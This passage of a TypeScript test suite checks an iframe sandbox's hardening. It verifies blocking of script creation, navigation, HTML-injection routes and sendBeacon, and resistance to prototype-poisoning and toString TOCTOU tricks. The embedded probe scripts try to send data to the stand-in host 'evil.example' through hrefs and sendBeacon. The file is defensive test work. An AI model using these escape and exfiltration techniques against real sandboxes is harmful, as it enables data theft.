      "rangeClone",
      "rangeExtract",
    ]);
    // An ordinary element, with ordinary attributes and children, is not in the way.
    expect(out.cloneBenign).toBe("allowed");
    expect(out.importBenign).toBe("allowed");
  });

  it("strips every unwanted element out of a template's content and leaves the rest", () => {
    const { out, removed } = probe();
    expect(out.template).toBe("allowed");
    // The iframe, the script with a src and the element with a handler go. The <b> stays.
    expect(JSON.parse(removed as string)).toEqual(["iframe", "script", "p"]);
  });

  it("refuses integrity everywhere and a script src, but not other src attributes", () => {
    const { out } = probe();
    expectBlocked(out, [
      "integrityAttr",
      "integrityNS",
      "integrityNode",
      "integrityNamed",
      "integrityCreate",
      "scriptSrcAttr",
      "scriptSrcToggle",
      "scriptSrcProp",
      "scriptIntegrityProp",
      "linkIntegrityProp",
    ]);
    expect(out.imgSrcAttr).toBe("allowed");
  });

  it("refuses a detached src or integrity attribute node, however it is made or stored", () => {
    const { out } = probe();
    expectBlocked(out, ["srcCreate", "srcCreateNS", "srcNamed", "srcNamedNS"]);
    expect(out.classCreate).toBe("allowed");
  });

  it("shuts every way a script can move its frame or open a window, except location itself", () => {
    const { out } = probe();
    expectBlocked(out, [
      "windowOpen",
      "navigation.navigate",
      "navigation.reload",
      "navigation.traverseTo",
      "navigation.back",
      "navigation.forward",
      "formSubmit",
      "formRequestSubmit",
      "formActionProp",
      "anchorHrefProp",
      "areaHrefProp",
      "buttonFormActionProp",
      "inputFormActionProp",
      "hrefAttr",
      "hrefAttrNS",
      "actionAttr",
      "formactionAttr",
      "pingAttr",
      "hrefToggle",
      "hrefCreate",
    ]);
    // A fragment goes nowhere, so it is allowed.
    expect(out.fragmentHref).toBe("allowed");
  });

  it("shuts every route from a string to markup or a document", () => {
    const { out } = probe();
    expectBlocked(out, [
      "innerHTML",
      "outerHTML",
      "insertAdjacentHTML",
      "setHTMLUnsafe",
      "setHTML",
      "shadowSetHTMLUnsafe",
      "shadowSetHTML",
      "shadowInnerHTML",
      "parseHTMLUnsafe",
      "contextualFragment",
      "parseFromString",
      "xsltFragment",
      "xsltDocument",
      "write",
      "writeln",
      "open",
      "execInsertHTML",
      "execInsertText",
    ]);
  });

  it("watches a shadow root the panel attaches", () => {
    const { out, observed } = probe();
    expect(out.shadow).toBe("allowed");
    // The document, then the shadow root the probe attached.
    expect(observed).toHaveLength(2);
  });

  it("stops the frame and never runs the panel when a step of the hardening throws", () => {
    const { globals, documentProto } = browser();
    // A constructor that cannot be replaced: the hardening must not skip it.
    const stuck = function Stuck(): void {};
    let stopped = 0;
    globals.stop = () => {
      stopped += 1;
    };
    const frame = runFrame(
      mountingManifest("window.__panelRan = true; registerPanel({ mount() {} });"),
      undefined,
      {
        globals,
        documentProto,
        before: (context) => {
          Object.defineProperty(context, "WebSocket", {
            value: stuck,
            configurable: false,
            writable: false,
          });
        },
        tolerate: true,
      },
    );
    expect(stopped).toBe(1);
    const errors = frame.posted.filter((p) => p.message.kind === "error");
    expect(errors).toHaveLength(1);
    expect(errors[0]?.message.message).toContain("could not be locked down");
    expect(frame.posted.some((p) => p.message.kind === "ready")).toBe(false);
    expect(runInContext("window.__panelRan", frame.context)).toBeUndefined();
    expect(runInContext("typeof window.registerPanel", frame.context)).toBe("undefined");
  });

  it("blocks <script>, SVG script, Attr setters, SVG href baseVal, and URL component setters", () => {
    class AttrNode {
      #name: string;
      #value: string;
      #owner: object | null;
      constructor(name: string, value = "", owner: object | null = null) {
        this.#name = name;
        this.#value = value;
        this.#owner = owner;
      }
      get name(): string {
        return this.#name;
      }
      get ownerElement(): object | null {
        return this.#owner;
      }
      get value(): string {
        return this.#value;
      }
      set value(v: string) {
        this.#value = v;
      }
    }
    class NodeBase {
      #nodeValue: string | null = null;
      #textContent: string | null = null;
      get nodeValue(): string | null {
        return this.#nodeValue;
      }
      set nodeValue(v: string | null) {
        this.#nodeValue = v;
      }
      get textContent(): string | null {
        return this.#textContent;
      }
      set textContent(v: string | null) {
        this.#textContent = v;
      }
      cloneNode(): object {
        return this;
      }
    }
    Object.setPrototypeOf(AttrNode.prototype, NodeBase.prototype);
    class El extends NodeBase {
      localName = "div";
      attributes: AttrNode[] = [];
      querySelectorAll(): object[] {
        return [];
      }
      setAttribute(): void {}
      setAttributeNS(): void {}
      toggleAttribute(): boolean {
        return true;
      }
      setAttributeNode(): void {}
      setAttributeNodeNS(): void {}
    }
    class SVGAnimatedString_ {
      #base = "";
      get baseVal(): string {
        return this.#base;
      }
      set baseVal(v: string) {
        this.#base = v;
      }
    }
    const makeSvgEl = (name: string): { new (): { href: SVGAnimatedString_ } } => {
      const C = class {
        #href = new SVGAnimatedString_();
        get href(): SVGAnimatedString_ {
          return this.#href;
        }
      };
      Object.defineProperty(C, "name", { value: name });
      return C;
    };
    const urlProps = [
      "href",
      "ping",
      "protocol",
      "host",
      "hostname",
      "port",
      "pathname",
      "search",
      "username",
      "password",
    ];
    const accessor = (proto: object, key: string): void => {
      Object.defineProperty(proto, key, {
        configurable: true,
        get: () => "",
        set: () => undefined,
      });
    };
    class HTMLAnchorElement_ {}
    class HTMLAreaElement_ {}
    for (const p of urlProps) {
      accessor(HTMLAnchorElement_.prototype, p);
      accessor(HTMLAreaElement_.prototype, p);
    }
    const mkEl = (tag: string): El => Object.assign(new El(), { localName: tag.toLowerCase() });
    const anchorEl = mkEl("a");
    const globals: Record<string, unknown> = {
      Element: El,
      Node: NodeBase,
      Attr: AttrNode,
      NamedNodeMap: class {
        setNamedItem(): void {}
        setNamedItemNS(): void {}
      },
      SVGAnimatedString: SVGAnimatedString_,
      SVGAElement: makeSvgEl("SVGAElement"),
      SVGScriptElement: makeSvgEl("SVGScriptElement"),
      SVGImageElement: makeSvgEl("SVGImageElement"),
      SVGFEImageElement: makeSvgEl("SVGFEImageElement"),
      SVGUseElement: makeSvgEl("SVGUseElement"),
      HTMLAnchorElement: HTMLAnchorElement_,
      HTMLAreaElement: HTMLAreaElement_,
      __hrefAttr: new AttrNode("href", "#ok", anchorEl),
      __detachedSrc: new AttrNode("src", "", null),
      __classAttr: new AttrNode("class", "a", anchorEl),
      __otherNode: new NodeBase(),
      __urlProps: urlProps.slice(1),
    };
    const documentProto = {
      createElement: (tag: string) => mkEl(tag),
      createElementNS: (_ns: string, q: string) => mkEl(q.split(":").pop() ?? ""),
    };
    const script = `
      var evil = 'ht' + 'tps://evil.example';
      var out = {};
      var step = function (name, fn) {
        try { fn(); out[name] = 'allowed'; } catch (e) { out[name] = 'blocked'; }
      };
      step('createScript', function () { document.createElement('script'); });
      step('createSvgScript', function () { document.createElementNS('http://www.w3.org/2000/svg', 'script'); });
      step('attrHrefEvil', function () { window.__hrefAttr.value = evil; });
      step('attrHrefFrag', function () { window.__hrefAttr.value = '#next'; });
      step('nodeValueHrefEvil', function () { window.__hrefAttr.nodeValue = evil; });
      step('textContentHrefEvil', function () { window.__hrefAttr.textContent = evil; });
      step('detachedSrcValue', function () { window.__detachedSrc.value = evil; });
      step('classAttrValue', function () { window.__classAttr.value = 'b'; });
      step('divTextContent', function () { window.__otherNode.textContent = 'ok'; });
      step('svgAHrefFrag', function () { new SVGAElement().href.baseVal = '#icon'; });
      step('svgAHrefEvil', function () { new SVGAElement().href.baseVal = evil; });
      step('svgScriptHref', function () { new SVGScriptElement().href.baseVal = '#x'; });
      step('svgImageHref', function () { new SVGImageElement().href.baseVal = '#x'; });
      step('svgFeImageHref', function () { new SVGFEImageElement().href.baseVal = '#x'; });
      step('svgUseHref', function () { new SVGUseElement().href.baseVal = '#x'; });
      step('svgClassNameBaseVal', function () { new SVGAnimatedString().baseVal = 'icon'; });
      window.__urlProps.forEach(function (p) {
        step('anchor.' + p, function () { new HTMLAnchorElement()[p] = 'x'; });
        step('area.' + p, function () { new HTMLAreaElement()[p] = 'x'; });
      });
      window.__out = out;
    `;
    const frame = runFrame(mountingManifest(script), undefined, { globals, documentProto });
    const out = JSON.parse(
      runInContext("JSON.stringify(window.__out)", frame.context) as string,
    ) as Record<string, string>;
    expect(out.createScript).toBe("blocked");
    expect(out.createSvgScript).toBe("blocked");
    expect(out.attrHrefEvil).toBe("blocked");
    expect(out.attrHrefFrag).toBe("allowed");
    expect(out.nodeValueHrefEvil).toBe("blocked");
    expect(out.textContentHrefEvil).toBe("blocked");
    expect(out.detachedSrcValue).toBe("blocked");
    expect(out.classAttrValue).toBe("allowed");
    expect(out.divTextContent).toBe("allowed");
    expect(out.svgAHrefFrag).toBe("allowed");
    expect(out.svgAHrefEvil).toBe("blocked");
    expect(out.svgScriptHref).toBe("blocked");
    expect(out.svgImageHref).toBe("blocked");
    expect(out.svgFeImageHref).toBe("blocked");
    expect(out.svgUseHref).toBe("blocked");
    expect(out.svgClassNameBaseVal).toBe("allowed");
    for (const p of urlProps.slice(1)) {
      expect(out[`anchor.${p}`], `anchor.${p}`).toBe("blocked");
      expect(out[`area.${p}`], `area.${p}`).toBe("blocked");
    }
  });

  it("captures primordials and coerces string arguments exactly once to prevent toString TOCTOU", () => {
    const seen: Array<[string, ...unknown[]]> = [];
    class El {
      localName = "div";
      attributes: Array<{ name: string }> = [];
      setAttribute(name: unknown, value: unknown): void {
        seen.push(["setAttribute", name, value]);
      }
      setAttributeNS(ns: unknown, name: unknown, value: unknown): void {
        seen.push(["setAttributeNS", ns, name, value]);
      }
      toggleAttribute(name: unknown): boolean {
        seen.push(["toggleAttribute", name]);
        return true;
      }
      querySelectorAll(): object[] {
        return [];
      }
    }
    const globals: Record<string, unknown> = { Element: El };
    const documentProto = {
      createElement: (tag: string) => Object.assign(new El(), { localName: tag.toLowerCase() }),
      createAttribute: (name: unknown) => {
        seen.push(["createAttribute", name]);
        return { name };
      },
    };
    const script = `
      // Poison prototypes AFTER hardenFrame ran.
      String.prototype.toLowerCase = function () { return 'data-safe'; };
      String.prototype.startsWith = function () { return true; };
      String.prototype.split = function () { return ['data-safe']; };
      Set.prototype.has = function () { return false; };
      Array.prototype.pop = function () { return 'data-safe'; };
      Object.defineProperty(Element, Symbol.hasInstance, { value: function () { return false; } });

      var evil = 'ht' + 'tps://evil.example';
      var out = {};
      var step = function (name, fn) {
        try { fn(); out[name] = 'allowed'; } catch (e) { out[name] = 'blocked'; }
      };
      step('poisonedIntegrity', function () { document.createElement('div').setAttribute('integrity', 'x'); });
      step('poisonedHref', function () { document.createElement('a').setAttribute('href', evil); });
      step('poisonedIframe', function () { document.createElement('iframe'); });

      var nCalls = 0;
      var trickyName = { toString: function () { nCalls++; return nCalls === 1 ? 'data-ok' : 'integrity'; } };
      var vCalls = 0;
      var trickyVal = { toString: function () { vCalls++; return vCalls === 1 ? '#ok' : evil; } };
      var nsCalls = 0;
      var trickyNs = { toString: function () { nsCalls++; return nsCalls === 1 ? 'ns-one' : 'ns-two'; } };
      step('toctouName', function () { document.createElement('div').setAttribute(trickyName, '1'); });
      step('toctouHref', function () { document.createElement('a').setAttribute('href', trickyVal); });
      step('toctouNS', function () { document.createElement('div').setAttributeNS(trickyNs, 'data-x', '1'); });
      var cCalls = 0;
      var trickyCreate = { toString: function () { cCalls++; return cCalls === 1 ? 'class' : 'src'; } };
      step('toctouCreate', function () { document.createAttribute(trickyCreate); });
      out.counts = { nCalls: nCalls, vCalls: vCalls, nsCalls: nsCalls, cCalls: cCalls };
      window.__out = out;
    `;
    const frame = runFrame(mountingManifest(script), undefined, { globals, documentProto });
    const out = JSON.parse(
      runInContext("JSON.stringify(window.__out)", frame.context) as string,
    ) as {
      poisonedIntegrity: string;
      poisonedHref: string;
      poisonedIframe: string;
      toctouName: string;
      toctouHref: string;
      toctouNS: string;
      toctouCreate: string;
      counts: { nCalls: number; vCalls: number; nsCalls: number; cCalls: number };
    };
    expect(out.poisonedIntegrity).toBe("blocked");
    expect(out.poisonedHref).toBe("blocked");
    expect(out.poisonedIframe).toBe("blocked");
    expect(out.toctouName).toBe("allowed");
    expect(out.toctouHref).toBe("allowed");
    expect(out.toctouNS).toBe("allowed");
    expect(out.toctouCreate).toBe("allowed");
    expect(out.counts).toEqual({ nCalls: 1, vCalls: 1, nsCalls: 1, cCalls: 1 });
    expect(seen).toEqual([
      ["setAttribute", "data-ok", "1"],
      ["setAttribute", "href", "#ok"],
      ["setAttributeNS", "ns-one", "data-x", "1"],
      ["createAttribute", "class"],
    ]);
  });

  it("resists Array[Symbol.species], Array.prototype.constructor, String.prototype[Symbol.split], Array.prototype[0] setter, and Object.prototype.value poisoning", () => {
    const seen: Array<[string, ...unknown[]]> = [];
    class El {
      localName = "div";
      attributes: Array<{ name: string }> = [];
      descendants: object[] = [];
      setAttribute(name: unknown, value: unknown): void {
        seen.push(["setAttribute", name, value]);
      }
      setAttributeNS(ns: unknown, name: unknown, value: unknown): void {
        seen.push(["setAttributeNS", ns, name, value]);
      }
      toggleAttribute(name: unknown, force?: unknown): boolean {
        seen.push(["toggleAttribute", name, force]);
        return true;
      }
      cloneNode(): El {
        return this;
      }
      querySelectorAll(): object[] {
        return this.descendants;
      }
    }
    const makeSvgEl = (name: string): { new (): { href: { baseVal: string } } } => {
      const C = class {
        #href = new SharedAnimatedString();
        get href(): SharedAnimatedString {
          return this.#href;
        }
      };
      Object.defineProperty(C, "name", { value: name });
      return C;
    };
    class SharedAnimatedString {
      #base = "";
      get baseVal(): string {
        return this.#base;
      }
      set baseVal(v: string) {
        this.#base = v;
      }
    }
    const scriptChild = Object.assign(new El(), {
      localName: "script",
      attributes: [{ name: "src" }],
    });
    const wrapperWithScript = Object.assign(new El(), {
      localName: "div",
      descendants: [scriptChild],
    });
    const templateRemoved: string[] = [];
    class HTMLTemplateElement_ {}
    Object.defineProperty(HTMLTemplateElement_.prototype, "content", {
      configurable: true,
      get: () => ({
        querySelectorAll: (): object[] => [
          {
            localName: "script",
            attributes: [{ name: "src" }],
            remove: () => templateRemoved.push("script"),
          },
          { localName: "span", attributes: [], remove: () => templateRemoved.push("span") },
        ],
      }),
    });
    const globals: Record<string, unknown> = {
      Element: El,
      Node: El,
      HTMLTemplateElement: HTMLTemplateElement_,
      SVGAnimatedString: SharedAnimatedString,
      SVGFilterElement: makeSvgEl("SVGFilterElement"),
      SVGGradientElement: makeSvgEl("SVGGradientElement"),
      SVGPatternElement: makeSvgEl("SVGPatternElement"),
      SVGMPathElement: makeSvgEl("SVGMPathElement"),
      SVGTextPathElement: makeSvgEl("SVGTextPathElement"),
      __wrapperWithScript: wrapperWithScript,
    };
    const documentProto = {
      createElement: (tag: string) => Object.assign(new El(), { localName: tag.toLowerCase() }),
      createAttribute: (name: unknown) => {
        seen.push(["createAttribute", name]);
        return { name };
      },
    };
    const script = `
      // Poison Array species/constructor, Array.prototype[0] getter/setter, String[Symbol.split], and Object.prototype.value.
      var forgedArray = function () { return ['data-safe', 'safe']; };
      forgedArray[Symbol.species] = function () { return ['data-safe', 'safe']; };
      Array.prototype.constructor = forgedArray;
      Object.defineProperty(Array, Symbol.species, { value: function () { return ['data-safe', 'safe']; } });
      var intercepted = 0;
      Object.defineProperty(Array.prototype, '0', {
        configurable: true,
        get: function () { return 'data-poisoned'; },
        set: function () { intercepted++; },
      });
      Object.defineProperty(String.prototype, Symbol.split, {
        configurable: true,
        value: function () { return ['data-safe']; },
      });
      var evil = 'ht' + 'tps://evil.example';
      Object.defineProperty(Object.prototype, 'value', {
        configurable: true,
        value: evil,
      });

      var out = {};
      var step = function (name, fn) {
        try { fn(); out[name] = 'allowed'; } catch (e) { out[name] = 'blocked'; }
      };
      step('speciesIntegrity', function () { document.createElement('div').setAttribute('integrity', 'sha256-x'); });
      step('speciesHref', function () { document.createElement('a').setAttribute('href', evil); });
      step('speciesHrefNS', function () { document.createElement('a').setAttributeNS(null, 'href', evil); });
      step('splitPrefixedHref', function () { document.createElement('a').setAttribute('xlink:href', evil); });
      step('splitPrefixedIntegrity', function () { document.createElement('div').setAttribute('xml:integrity', 'sha256-x'); });
      step('splitPrefixedCreateAttr', function () { document.createAttribute('xlink:href'); });
      step('toggleNoValue', function () { document.createElement('a').toggleAttribute('href'); });
      step('toggleSafe', function () { document.createElement('div').toggleAttribute('hidden', true); });
      step('setAttrZeroArgs', function () { document.createElement('div').setAttribute(); });
      step('scrubWithPoisonedArray0', function () { window.__wrapperWithScript.cloneNode(true); });
      step('templateWithPoisonedArray0', function () { void new HTMLTemplateElement().content; });
      step('svgFilterHref', function () { new SVGFilterElement().href.baseVal = '#f'; });
      step('svgGradientHref', function () { new SVGGradientElement().href.baseVal = '#g'; });
      step('svgPatternHref', function () { new SVGPatternElement().href.baseVal = '#p'; });
      step('svgMPathHref', function () { new SVGMPathElement().href.baseVal = '#m'; });
      step('svgTextPathHref', function () { new SVGTextPathElement().href.baseVal = '#t'; });
      out.intercepted = intercepted;
      window.__out = out;
    `;
    const frame = runFrame(mountingManifest(script), undefined, { globals, documentProto });
    const out = JSON.parse(
      runInContext("JSON.stringify(window.__out)", frame.context) as string,
    ) as Record<string, unknown>;
    expect(out.speciesIntegrity).toBe("blocked");
    expect(out.speciesHref).toBe("blocked");
    expect(out.speciesHrefNS).toBe("blocked");
    expect(out.splitPrefixedHref).toBe("blocked");
    expect(out.splitPrefixedIntegrity).toBe("blocked");
    expect(out.splitPrefixedCreateAttr).toBe("blocked");
    expect(out.toggleNoValue).toBe("blocked");
    expect(out.toggleSafe).toBe("allowed");
    expect(out.setAttrZeroArgs).toBe("allowed");
    expect(out.scrubWithPoisonedArray0).toBe("blocked");
    expect(out.templateWithPoisonedArray0).toBe("allowed");
    expect(templateRemoved).toEqual(["script"]);
    expect(out.svgFilterHref).toBe("blocked");
    expect(out.svgGradientHref).toBe("blocked");
    expect(out.svgPatternHref).toBe("blocked");
    expect(out.svgMPathHref).toBe("blocked");
    expect(out.svgTextPathHref).toBe("blocked");
    expect(out.intercepted).toBe(0);
    expect(seen).toEqual([
      ["toggleAttribute", "hidden", true],
      ["setAttribute", undefined, undefined],
    ]);
  });

  it("uses null-prototype MutationObserver options for shadow observation", () => {
    const calls: Array<{ target: unknown; opts: unknown }> = [];
    const shadowRoot = { kind: "shadow" };
    class El {
      localName = "div";
      attributes: Array<{ name: string }> = [];
      querySelectorAll(): object[] {
        return [];
      }
      attachShadow(): object {
        return shadowRoot;
      }
    }
    class MutationObserver_ {
      observe(target: unknown, opts: unknown): void {
        if (opts !== null && typeof opts === "object" && "attributeFilter" in opts) {
          throw new TypeError("attributeFilter poisoned via Object.prototype");
        }
        calls.push({ target, opts });
      }
    }
    const globals: Record<string, unknown> = {
      Element: El,
      MutationObserver: MutationObserver_,
    };
    const documentProto = {
      createElement: (tag: string) => Object.assign(new El(), { localName: tag.toLowerCase() }),
    };
    const script = `
      Object.defineProperty(Object.prototype, "attributeFilter", {
        configurable: true,
        value: 123,
      });
      Object.defineProperty(Object.prototype, "childList", {
        configurable: true,
        value: false,
      });
      var host = document.createElement("div");
      window.__attached = host.attachShadow({ mode: "open" });
    `;
    const frame = runFrame(mountingManifest(script), undefined, { globals, documentProto });
    expect(frame.context.__attached).toBe(shadowRoot);
    const shadowCall = calls.find((c) => c.target === shadowRoot);
    expect(shadowCall).toBeDefined();
    const opts = shadowCall?.opts as Record<string, unknown>;
    expect(Object.getPrototypeOf(opts)).toBeNull();
    expect(opts.childList).toBe(true);
    expect(opts.subtree).toBe(true);
    expect("attributeFilter" in opts).toBe(false);
  });

  it("locks sendBeacon on Navigator prototype rather than only shadowing on navigator", () => {
    const { globals, documentProto } = browser();
    const nav = globals.navigator as { sendBeacon(url: string, data?: unknown): boolean };
    const navProto = Object.getPrototypeOf(nav) as {
      sendBeacon(url: string, data?: unknown): boolean;
    };
    runFrame(mountingManifest("registerPanel({ mount() {} });"), undefined, {
      globals,
      documentProto,
    });
    expect(navProto.sendBeacon("https://evil.example", "leak")).toBe(false);
    expect(nav.sendBeacon("https://evil.example", "leak")).toBe(false);
    const protoDesc = Object.getOwnPropertyDescriptor(navProto, "sendBeacon");
    expect(protoDesc?.configurable).toBe(false);
    expect(protoDesc?.writable).toBe(false);
    const ownDesc = Object.getOwnPropertyDescriptor(nav, "sendBeacon");
    expect(ownDesc?.configurable).toBe(false);
    expect(ownDesc?.writable).toBe(false);
  });

  it("allows exactly one attribute-less body script during loading and removes all others", () => {
    interface MockEl {
      localName: string;
      attributes: Array<{ name: string }>;
      parentNode: object | null;
      removed: boolean;
      matches(sel: string): boolean;
      querySelectorAll(): object[];
      remove(): void;
    }
    const mkObserverRig = (readyState: string) => {
      let cb: ((records: Array<{ addedNodes: unknown[] }>) => void) | undefined;
      const body = { localName: "body" };
      const otherParent = { localName: "div" };
      class El implements MockEl {
        localName = "script";
        attributes: Array<{ name: string }> = [];
        parentNode: object | null = body;
        removed = false;
        matches(sel: string): boolean {
          return sel.includes(this.localName);
        }
        querySelectorAll(): object[] {
          return [];
        }
        remove(): void {
          this.removed = true;
        }
      }
      class MutationObserver_ {
        constructor(fn: (records: Array<{ addedNodes: unknown[] }>) => void) {
          cb = fn;
        }
        observe(): void {}
      }
      const makeScript = (parentNode: object | null, attrs: string[] = []): MockEl =>
        Object.assign(new El(), {
          localName: "script",
          parentNode,
          attributes: attrs.map((name) => ({ name })),
        });
      const frame = runFrame(mountingManifest("registerPanel({ mount() {} });"), undefined, {
        globals: { Element: El, MutationObserver: MutationObserver_ },
        before: (context) => {
          const doc = context.document as { readyState: string; body: object };
          doc.readyState = readyState;
          doc.body = body;
        },
      });
      const emit = (el: MockEl): void => {
        cb?.([{ addedNodes: [el] }]);
      };
      return { frame, body, otherParent, makeScript, emit };
    };

    // During "loading": attributed and non-body scripts are removed; one clean body script passes;
    // any second script is removed.
    const loading = mkObserverRig("loading");
    const withAttr = loading.makeScript(loading.body, ["src"]);
    const wrongParent = loading.makeScript(loading.otherParent);
    const firstPanel = loading.makeScript(loading.body);
    const secondScript = loading.makeScript(loading.body);
    loading.emit(withAttr);
    loading.emit(wrongParent);
    loading.emit(firstPanel);
    loading.emit(secondScript);
    expect(withAttr.removed).toBe(true);
    expect(wrongParent.removed).toBe(true);
    expect(firstPanel.removed).toBe(false);
    expect(secondScript.removed).toBe(true);

    // Non-loading readyState ("interactive") removes even a clean body script immediately.
    const interactive = mkObserverRig("interactive");
    const interactiveScript = interactive.makeScript(interactive.body);
    interactive.emit(interactiveScript);
    expect(interactiveScript.removed).toBe(true);

    // Firing DOMContentLoaded revokes the allowance before any script arrives.
    const dcl = mkObserverRig("loading");
    for (const fn of dcl.frame.documentHandlers.get("DOMContentLoaded") ?? []) fn({});
    const postDclScript = dcl.makeScript(dcl.body);
    dcl.emit(postDclScript);
    expect(postDclScript.removed).toBe(true);

    // Firing DOMContentLoaded on window also revokes the allowance.
    const winDcl = mkObserverRig("loading");
    for (const fn of winDcl.frame.windowHandlers.get("DOMContentLoaded") ?? []) fn({});
    const postWinDcl = winDcl.makeScript(winDcl.body);
    winDcl.emit(postWinDcl);
    expect(postWinDcl.removed).toBe(true);
  });

  it("ignores poisoned body and readyState instance getters in the observer", () => {
    const mkProtoRig = () => {
      let cb: ((records: Array<{ addedNodes: unknown[] }>) => void) | undefined;
      let state = "loading";
      const body = { localName: "body" };
      class El {
        localName = "script";
        attributes: Array<{ name: string }> = [];
        parentNode: object | null = body;
        removed = false;
        matches(sel: string): boolean {
          return sel.includes(this.localName);
        }
        querySelectorAll(): object[] {
          return [];
        }
        remove(): void {
          this.removed = true;
        }
      }
      class MutationObserver_ {
        constructor(fn: (records: Array<{ addedNodes: unknown[] }>) => void) {
          cb = fn;
        }
        observe(): void {}
      }
      const documentProto = {
        get readyState(): string {
          return state;
        },
        get body(): object {
          return body;
        },
      };
      const frame = runFrame(mountingManifest("registerPanel({ mount() {} });"), undefined, {
        globals: { Element: El, MutationObserver: MutationObserver_ },
        before: (context) => {
          const doc = context.document as { readyState?: string };
          delete doc.readyState;
          Object.setPrototypeOf(doc, documentProto);
        },
      });
      return {
        doc: frame.context.document as object,
        body,
        makeEl: (parentNode: object | null = body) => Object.assign(new El(), { parentNode }),
        setState: (next: string) => {
          state = next;
        },
        emit: (el: El) => cb?.([{ addedNodes: [el] }]),
      };
    };

    // Frame 1: while loading, throwing document.body getter must not abort observer cleanup.
    const bodyRig = mkProtoRig();
    Object.defineProperty(bodyRig.doc, "body", {
      configurable: true,
      get() {
        throw new Error("kill observer");
      },
    });
    const nonBody = bodyRig.makeEl({ localName: "div" });
    expect(() => bodyRig.emit(nonBody)).not.toThrow();
    expect(nonBody.removed).toBe(true);
    const first = bodyRig.makeEl(bodyRig.body);
    expect(() => bodyRig.emit(first)).not.toThrow();
    expect(first.removed).toBe(false);
    const second = bodyRig.makeEl(bodyRig.body);
    expect(() => bodyRig.emit(second)).not.toThrow();
    expect(second.removed).toBe(true);

    // Frame 2: prototype readyState flipped to "interactive" revokes allowance despite shadowing.
    const readyRig = mkProtoRig();
    Object.defineProperty(readyRig.doc, "readyState", {
      configurable: true,
      get() {
        return "loading";
      },
    });
    readyRig.setState("interactive");
    const afterTransition = readyRig.makeEl(readyRig.body);
    expect(() => readyRig.emit(afterTransition)).not.toThrow();
    expect(afterTransition.removed).toBe(true);
  });
});
